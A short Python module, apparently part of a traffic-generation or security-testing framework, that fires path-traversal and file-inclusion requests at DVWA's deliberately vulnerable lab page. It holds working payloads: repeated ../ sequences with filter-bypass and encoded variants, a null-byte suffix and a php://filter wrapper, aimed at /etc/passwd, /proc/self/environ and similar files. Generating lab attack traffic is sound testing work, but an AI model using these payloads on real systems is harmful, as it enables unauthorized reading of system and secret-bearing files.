"""Path traversal against DVWA's file-inclusion page: one GET with a ../ sequence of varying depth per step."""
from bots.common import http

ATTACK_TYPE = "traversal"
DEFAULT_RATE = 1.0
TARGET_KEYS = ("dvwa",)
EVENTS_PER_ACTION = 1.0

TARGET_FILES = ["etc/passwd", "etc/hosts", "etc/group", "etc/issue", "proc/self/environ", "proc/version",
                "windows/win.ini"]
# Plain, filter-bypass, backslash and pre-encoded (double-encoded on the wire) forms.
STEPS = ["../", "../", "....//", "..\\", "%2e%2e%2f", "..%2f"]


def step(ctx):
    rng = ctx.rng
    page = rng.choice(STEPS) * rng.randint(1, 8) + rng.choice(TARGET_FILES)
    variant = rng.random()
    if variant < 0.1:
        page = "/" + rng.choice(TARGET_FILES)
    elif variant < 0.2:
        page = "php://filter/convert.base64-encode/resource=index.php"
    elif variant < 0.3:
        page += "%00"
    http(ctx, "GET", f"{ctx.targets['dvwa']}/vulnerabilities/fi/",
         params={"page": page}, cookies={"security": "low"})
